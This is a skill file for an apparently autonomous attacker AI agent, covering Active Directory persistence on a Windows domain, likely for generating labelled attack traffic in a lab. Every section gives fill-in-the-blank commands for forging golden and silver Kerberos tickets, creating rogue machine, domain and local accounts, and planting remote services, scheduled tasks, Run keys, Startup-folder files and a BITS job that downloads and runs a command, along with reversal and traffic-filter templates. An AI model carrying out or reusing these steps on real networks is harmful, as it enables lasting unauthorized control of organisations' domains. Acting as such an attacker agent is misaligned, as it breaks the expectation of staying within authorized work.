---
name: ad-persistence
description: Persistence-phase Active Directory skill for an attacker agent on a domain-joined Windows host. Covers golden/silver tickets, adding domain/local users and machine accounts, scheduled tasks, Run keys, startup folder, BITS jobs, and service persistence. Load this skill when the task names ad-persistence. Scripts and state.json live in the shared ad-attack skill. Every task must write a display-filter-only {task_id}.txt via write_filter.py.
---

# AD Persistence Skill

Load this skill **only** when the dispatched task names `ad-persistence`. Do not load other phase catalogs.

**Shared runtime.** `cd` to `~/.config/opencode/skills/ad-attack` (or the packaged `attacker/skills/ad-attack`) before any `python scripts/...` call. Follow the Mandatory Execution Protocol in the `ad-attack` skill, including Step 5 (write `{task_id}.txt`).

**Traffic filter contract.** Time-window slicing is a later extract step. This skill writes **only** a Wireshark display filter — never a tshark command, never `frame.time_epoch`. Copy the technique Template and replace angle brackets only. The shapes in ad-attack Step 5 are: one address pair; a domain-controller clause joined with `||` to a target clause; or one subnet sweep. Do not list every scanned host. Do not put three `ip.addr` tests in one `&&` group. Host-local techniques with no packets use `frame.number == 0`.

# Phase 5: Persistence

## 5.1 Golden Ticket

- Technique id: `persistence.golden-ticket`
- ATT&CK: T1558.001 (Steal or Forge Kerberos Tickets: Golden Ticket)

Purpose: forge a TGT signed with the `krbtgt` hash for long-term domain access.

Inputs: the `krbtgt` user object's `ntlm_hash`, `domain.domain_sid`, `domain.name`.

Procedure (one atomic action):

```
python -m impacket.examples.ticketer -nthash <krbtgt-hash> -domain-sid <domain.domain_sid> -domain <domain.name> <username>
```

Use the forged ticket:

```
$env:KRB5CCNAME = "<username>.ccache"
python -m impacket.examples.psexec -k -no-pass <domain.name>/<username>@<domain.dc_fqdn>
```

Outputs:

```
python scripts/state.py add tickets.golden '{"principal": "<username>", "ccache_file": "<username>.ccache"}'
```

Rollback: if the ticket is rejected, the `krbtgt` hash or SID is stale — `mark-stale` the `krbtgt` user object / `domain.domain_sid` and re-run DCSync.

Traffic Filter (mandatory; expression only — no tshark command, no `frame.time_epoch`). Copy the Template and replace only `<attacker-ip>`, `<dc-ip>`, `<target-ip>`, `<lab-cidr>`, and `<listener-ip>`. Do not move any `||` outside its parentheses. A same-task extra action is another complete clause joined with `||`. Then:

```
python scripts/write_filter.py --expression "<filled display filter>"
```

Template:

```
(ip.addr == <attacker-ip> && ip.addr == <dc-ip>) && (kerberos || tcp.port == 88 || udp.port == 88 || smb || msrpc || tcp.port == 445 || tcp.port == 135)
```


## 5.2 Silver Ticket
- Technique id: `persistence.silver-ticket`
- ATT&CK: T1558.002 (Steal or Forge Kerberos Tickets: Silver Ticket)

Purpose: forge a service ticket signed with a specific service account hash.

Inputs: a service account user object's `ntlm_hash`, `domain.domain_sid`, `domain.name`, target `spn`.

Procedure (one atomic action):

```
python -m impacket.examples.ticketer -nthash <service-hash> -domain-sid <domain.domain_sid> -domain <domain.name> -spn <spn> <username>
```

Use it against that service:

```
$env:KRB5CCNAME = "<username>.ccache"
python -m impacket.examples.psexec -k -no-pass <domain.name>/<username>@<target-fqdn>
```

Common SPNs: `cifs/<host-fqdn>`, `HOST/<host-fqdn>`, `ldap/<dc-fqdn>`.

Outputs:

```
python scripts/state.py add tickets.silver '{"spn": "<spn>", "principal": "<username>", "ccache_file": "<username>.ccache"}'
```

Rollback: if rejected, `mark-stale` the service account user object and re-run `credential.dump-secrets`.

Traffic Filter (mandatory; expression only — no tshark command, no `frame.time_epoch`). Copy the Template and replace only `<attacker-ip>`, `<dc-ip>`, `<target-ip>`, `<lab-cidr>`, and `<listener-ip>`. Do not move any `||` outside its parentheses. A same-task extra action is another complete clause joined with `||`. Then:

```
python scripts/write_filter.py --expression "<filled display filter>"
```

Template:

```
(ip.addr == <attacker-ip> && ip.addr == <target-ip>) && (kerberos || smb || msrpc || tcp.port == 88 || tcp.port == 445 || tcp.port == 135)
```


## 5.3 Create Machine Account
- Technique id: `persistence.add-computer`
- ATT&CK: T1136.002 (Create Account: Domain Account)

Purpose: add a machine account (default MAQ permits it) for later domain operations.

Inputs: `domain.name`, `domain.dc_ip`, an account with `password` from `users`, and `campaign.machine_account` (the chosen name + password). If `campaign.machine_account` is empty, decide an attacker-chosen computer name and password, store them in `campaign.machine_account`, then run the command. Adding a new machine account is allowed; it does not modify any existing account.

Procedure (one atomic action):

```
python -m impacket.examples.addcomputer -computer-name '<campaign.machine_account.name>' -computer-pass '<campaign.machine_account.password>' -dc-ip <domain.dc_ip> <domain.name>/<user>:<password>
```

Outputs:

```
python scripts/state.py add users '{"username": "<campaign.machine_account.name>", "password": "<campaign.machine_account.password>", "is_machine_account": true, "source": "persistence.add-computer"}'
python scripts/changes.py add '{"kind": "create_machine_account", "technique_id": "persistence.add-computer", "target": "<campaign.machine_account.name>", "summary": "Created machine account <campaign.machine_account.name>", "reversal": "Remove-ADComputer -Identity <campaign.machine_account.name>"}'
```

Rollback: if the machine account no longer works, `mark-stale` it and re-create.

Traffic Filter (mandatory; expression only — no tshark command, no `frame.time_epoch`). Copy the Template and replace only `<attacker-ip>`, `<dc-ip>`, `<target-ip>`, `<lab-cidr>`, and `<listener-ip>`. Do not move any `||` outside its parentheses. A same-task extra action is another complete clause joined with `||`. Then:

```
python scripts/write_filter.py --expression "<filled display filter>"
```

Template:

```
(ip.addr == <attacker-ip> && ip.addr == <dc-ip>) && (ldap || smb || kerberos || tcp.port == 389 || tcp.port == 445 || tcp.port == 88)
```

## 5.4 Windows Service Persistence
- Technique id: `persistence.service`
- ATT&CK: T1543.003 (Create or Modify System Process: Windows Service)

Purpose: install a new Windows service on a compromised host for persistence. This creates a host-local service and does **not** modify any existing AD account (allowed by the domain mutation constraints); record it in `changes.json`.

Inputs: an admin user object with `password` from `users`, the target host, and the service command.

Procedure (one atomic action):

```
python -m impacket.examples.wmiexec <domain.name>/<user>:<password>@<target-ip> 'sc create <svc-name> binPath= "cmd /c <command>" start= auto'
```

Outputs:

```
python scripts/state.py add files '{"path": "<svc-name>", "description": "persistence service on <target-ip>"}'
python scripts/changes.py add '{"kind": "other", "technique_id": "persistence.service", "target": "<target-ip>", "summary": "Created service <svc-name> on <target-ip>", "reversal": "sc \\\\<target-ip> delete <svc-name>"}'
```

Rollback: if the service is removed, `mark-stale` the file entry and re-create.


Traffic Filter (mandatory; expression only — no tshark command, no `frame.time_epoch`). Copy the Template and replace only `<attacker-ip>`, `<dc-ip>`, `<target-ip>`, `<lab-cidr>`, and `<listener-ip>`. Do not move any `||` outside its parentheses. A same-task extra action is another complete clause joined with `||`. Then:

```
python scripts/write_filter.py --expression "<filled display filter>"
```

Template:

```
(ip.addr == <attacker-ip> && ip.addr == <dc-ip> && (kerberos || tcp.port == 88 || udp.port == 88)) || (ip.addr == <attacker-ip> && ip.addr == <target-ip> && (msrpc || smb || tcp.port == 135 || tcp.port == 445))
```


## 5.5 Create Domain User

- Technique id: `persistence.add-user`
- ATT&CK: T1136.002 (Create Account: Domain Account)

Purpose: add a **new** domain user. Do not reset or edit any existing account.

Inputs: `domain.name`, an account with `password` from `users` that can create users. Choose a new username and password (task-text intent, or store under `campaign` then run). Adding a new user is allowed.

Procedure (one atomic action):

```
net user <new-username> <new-password> /add /domain
```

Outputs:

```
python scripts/state.py add users '{"username": "<new-username>", "password": "<new-password>", "source": "persistence.add-user"}'
python scripts/changes.py add '{"kind": "create_user", "technique_id": "persistence.add-user", "target": "<new-username>", "summary": "Created domain user <new-username>", "reversal": "net user <new-username> /delete /domain"}'
```

Rollback: if the user cannot log on, `mark-stale` it and re-create with a different name (do not reset an existing account).

Traffic Filter (mandatory; expression only — no tshark command, no `frame.time_epoch`). Copy the Template and replace only `<attacker-ip>`, `<dc-ip>`, `<target-ip>`, `<lab-cidr>`, and `<listener-ip>`. Do not move any `||` outside its parentheses. A same-task extra action is another complete clause joined with `||`. Then:

```
python scripts/write_filter.py --expression "<filled display filter>"
```

Template:

```
(ip.addr == <attacker-ip> && ip.addr == <dc-ip>) && (ldap || smb || kerberos || tcp.port == 389 || tcp.port == 445 || tcp.port == 88)
```


## 5.6 Create Local User

- Technique id: `persistence.local-user`
- ATT&CK: T1136.001 (Create Account: Local Account)

Purpose: add a local SAM user on the attack host.

Inputs: none from domain state. Choose a new local username and password.

Procedure (one atomic action):

```
net user <new-username> <new-password> /add
```

Outputs:

```
python scripts/state.py add users '{"username": "<new-username>", "password": "<new-password>", "source": "persistence.local-user"}'
python scripts/changes.py add '{"kind": "other", "technique_id": "persistence.local-user", "target": "<new-username>", "summary": "Created local user <new-username> on attack host", "reversal": "net user <new-username> /delete"}'
```

Rollback: if the account is missing, re-create. Do not modify existing local accounts.

Traffic Filter (mandatory; expression only — no tshark command, no `frame.time_epoch`). Copy the Template and replace only `<attacker-ip>`, `<dc-ip>`, `<target-ip>`, `<lab-cidr>`, and `<listener-ip>`. Do not move any `||` outside its parentheses. A same-task extra action is another complete clause joined with `||`. Then:

```
python scripts/write_filter.py --expression "<filled display filter>"
```

Template:

```
frame.number == 0
```


## 5.7 Scheduled Task Persistence

- Technique id: `persistence.scheduled-task`
- ATT&CK: T1053.005 (Scheduled Task/Job: Scheduled Task)

Purpose: create a **new** scheduled task on the attack host or a compromised host. Do not modify an existing task.

Inputs: for a remote host, an admin user object with `password` from `users` plus the target host. Command line is a task-text intent (or a path already in `campaign.tools` / `files[]`).

Procedure (one atomic action). Local:

```
schtasks /create /tn <task-name> /tr "<command>" /sc onlogon /rl limited /f
```

Remote (same technique, when the target is a host in `hosts[]`):

```
python -m impacket.examples.wmiexec <domain.name>/<user>:<password>@<target-ip> 'schtasks /create /tn <task-name> /tr "<command>" /sc onlogon /f'
```

Outputs:

```
python scripts/state.py add files '{"path": "<task-name>", "description": "persistence scheduled task on <target>"}'
python scripts/changes.py add '{"kind": "other", "technique_id": "persistence.scheduled-task", "target": "<target>", "summary": "Created scheduled task <task-name>", "reversal": "schtasks /delete /tn <task-name> /f"}'
```

Rollback: if the task is removed, `mark-stale` the file entry and re-create.

Traffic Filter (mandatory; expression only — no tshark command, no `frame.time_epoch`). Copy the Template and replace only `<attacker-ip>`, `<dc-ip>`, `<target-ip>`, `<lab-cidr>`, and `<listener-ip>`. Do not move any `||` outside its parentheses. A same-task extra action is another complete clause joined with `||`. Then:

```
python scripts/write_filter.py --expression "<filled display filter>"
```

Template (local use `frame.number == 0`; remote use):

```
(ip.addr == <attacker-ip> && ip.addr == <dc-ip> && (kerberos || tcp.port == 88 || udp.port == 88)) || (ip.addr == <attacker-ip> && ip.addr == <target-ip> && (msrpc || smb || tcp.port == 135 || tcp.port == 445))
```


## 5.8 Registry Run Key

- Technique id: `persistence.run-key`
- ATT&CK: T1547.001 (Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder)

Purpose: add a **new** Run-key value on the attack host or a compromised host.

Inputs: for a remote host, an admin user object with `password` from `users` plus the target host. The command to persist is a task-text intent.

Procedure (one atomic action). Prefer HKCU when not elevated; HKLM when the session is admin:

```
python -m impacket.examples.wmiexec <domain.name>/<user>:<password>@<target-ip> 'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v <value-name> /t REG_SZ /d "<command>" /f'
```

Local variant: the same `reg add` without wmiexec.

Outputs:

```
python scripts/state.py add files '{"path": "<value-name>", "description": "Run key on <target>"}'
python scripts/changes.py add '{"kind": "other", "technique_id": "persistence.run-key", "target": "<target>", "summary": "Added Run key <value-name>", "reversal": "reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v <value-name> /f"}'
```

Rollback: if the value is gone, re-add. Do not overwrite unrelated Run values.

Traffic Filter (mandatory; expression only — no tshark command, no `frame.time_epoch`). Copy the Template and replace only `<attacker-ip>`, `<dc-ip>`, `<target-ip>`, `<lab-cidr>`, and `<listener-ip>`. Do not move any `||` outside its parentheses. A same-task extra action is another complete clause joined with `||`. Then:

```
python scripts/write_filter.py --expression "<filled display filter>"
```

Template (local use `frame.number == 0`; remote use):

```
(ip.addr == <attacker-ip> && ip.addr == <dc-ip> && (kerberos || tcp.port == 88 || udp.port == 88)) || (ip.addr == <attacker-ip> && ip.addr == <target-ip> && (msrpc || smb || tcp.port == 135 || tcp.port == 445))
```


## 5.9 Startup Folder

- Technique id: `persistence.startup-folder`
- ATT&CK: T1547.001 (Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder)

Purpose: drop a file into the common Startup folder on a compromised host.

Inputs: a user object with `password` from `users`, the target host, and a local file from `files[]` or `campaign.tools`.

Procedure (one atomic action):

```
python -m impacket.examples.smbclient <domain.name>/<user>:<password>@<target-fqdn>
```

Inside: `use C$`, `put <local-file> ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\<name>`, `exit`.

Outputs:

```
python scripts/state.py add files '{"path": "<name>", "description": "Startup folder drop on <target-ip>"}'
python scripts/changes.py add '{"kind": "other", "technique_id": "persistence.startup-folder", "target": "<target-ip>", "summary": "Dropped <name> in Startup folder", "reversal": "del \\\\\\<target-ip>\\C$\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\<name>"}'
```

Rollback: if the file is removed, `put` again.

Traffic Filter (mandatory; expression only — no tshark command, no `frame.time_epoch`). Copy the Template and replace only `<attacker-ip>`, `<dc-ip>`, `<target-ip>`, `<lab-cidr>`, and `<listener-ip>`. Do not move any `||` outside its parentheses. A same-task extra action is another complete clause joined with `||`. Then:

```
python scripts/write_filter.py --expression "<filled display filter>"
```

Template:

```
(ip.addr == <attacker-ip> && ip.addr == <dc-ip> && (kerberos || tcp.port == 88 || udp.port == 88)) || (ip.addr == <attacker-ip> && ip.addr == <target-ip> && (smb || tcp.port == 445 || tcp.port == 139))
```


## 5.10 BITS Job Persistence

- Technique id: `persistence.bits-job`
- ATT&CK: T1197 (BITS Jobs)

Purpose: create a **new** BITS job on the attack host (or a compromised host) as persistence.

Inputs: a local or staged file (`files[]`). Optional: a reachable HTTP URL on a host in `state` (do not stand up a new C2). For remote install, an admin user object with `password`.

Procedure (one atomic action). Local:

```
bitsadmin /create /download <job-name> && bitsadmin /addfile <job-name> http://<target-ip>/<file> C:\Windows\Temp\<file> && bitsadmin /SetNotifyCmdLine <job-name> cmd.exe "/c <command>" && bitsadmin /resume <job-name>
```

Or PowerShell: `Start-BitsTransfer` / `Add-BitsFile` against `http://<target-ip>/` or a UNC already in `hosts[].shares`.

Outputs:

```
python scripts/state.py add files '{"path": "<job-name>", "description": "BITS persistence job"}'
python scripts/changes.py add '{"kind": "other", "technique_id": "persistence.bits-job", "target": "<job-name>", "summary": "Created BITS job <job-name>", "reversal": "bitsadmin /cancel <job-name>"}'
```

Rollback: if the job is cancelled, re-create.

Traffic Filter (mandatory; expression only — no tshark command, no `frame.time_epoch`). Copy the Template and replace only `<attacker-ip>`, `<dc-ip>`, `<target-ip>`, `<lab-cidr>`, and `<listener-ip>`. Do not move any `||` outside its parentheses. A same-task extra action is another complete clause joined with `||`. Then:

```
python scripts/write_filter.py --expression "<filled display filter>"
```

Template (purely local job with no network: `frame.number == 0`; otherwise):

```
(ip.addr == <attacker-ip> && ip.addr == <dc-ip> && (kerberos || tcp.port == 88 || udp.port == 88)) || (ip.addr == <attacker-ip> && ip.addr == <target-ip> && (http || smb || tcp.port == 80 || tcp.port == 445))
```

